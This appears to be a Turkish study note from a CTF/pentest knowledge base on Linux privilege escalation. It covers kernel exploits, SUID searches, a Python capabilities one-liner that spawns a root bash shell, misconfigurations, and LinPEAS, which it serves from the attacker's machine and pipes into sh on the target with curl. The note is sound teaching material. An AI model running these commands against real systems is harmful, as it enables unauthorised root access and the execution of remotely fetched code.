---
baslik: "Yetki Yükseltme"
etiketler: [privilege-escalation, post-exploitation, linux, root]
kategori: kavram
olusturulma: 2026-04-10
guncelleme: 2026-04-10
kaynak_sayisi: 1
ilgili_kaynaklar: [94 Yetki Yükseltme.txt]
---

# Yetki Yükseltme (Privilege Escalation)

Yetki yükseltme, bir sisteme sınırlı yetkilerle giriş yaptıktan sonra **root** veya **administrator** seviyesine çıkma sürecidir. [[post-exploitation]] aşamasının en kritik adımlarından biridir.

## Neden Gerekli?

- Sisteme normal kullanıcı olarak girildiğinde tüm dosya ve servislere erişilemez
- Root/admin yetkisi olmadan hassas veriler okunamaz
- CTF'lerde genellikle **user flag** ve **root flag** olmak üzere iki bayrak bulunur

## Linux Yetki Yükseltme Yöntemleri

### 1. Kernel Exploit'ları
İşletim sistemi çekirdeğindeki bilinen zafiyetler (CVE) kullanılır:
```bash
uname -a   # Kernel versiyonunu öğren
```

### 2. SUID/Capabilities Binary'leri
Özel izinlere sahip dosyalar kötüye kullanılabilir:
```bash
find / -perm -u=s -type f 2>/dev/null   # SUID dosyaları bul
```

**Capabilities** örneği (Python ile root olma):
```bash
/usr/bin/python3.8 -c 'import os; os.setuid(0); os.system("/bin/bash")'
```

### 3. Yanlış Yapılandırmalar
- Yazılabilir `/etc/passwd` veya `/etc/shadow`
- Sudo kuralları (`sudo -l`)
- Cron job'lar

### 4. Otomatik Enumeration Script'leri
**LinPEAS** en popüler otomatik tarama aracıdır:
```bash
# Kali'den dosya transferi
python3 -m http.server 8080

# Hedef makinede çalıştırma
curl http://<ip>:8080/linpeas.sh | sh
```

> LinPEAS, yetki yükseltme açıkları olabilecek noktaları sarı/kırmızı renkle vurgular.

## İlgili Sayfalar

- [[post-exploitation]]
- [[reverse-shell]]
- [[linux]]
- [[metasploit]]
- [[ctf]]
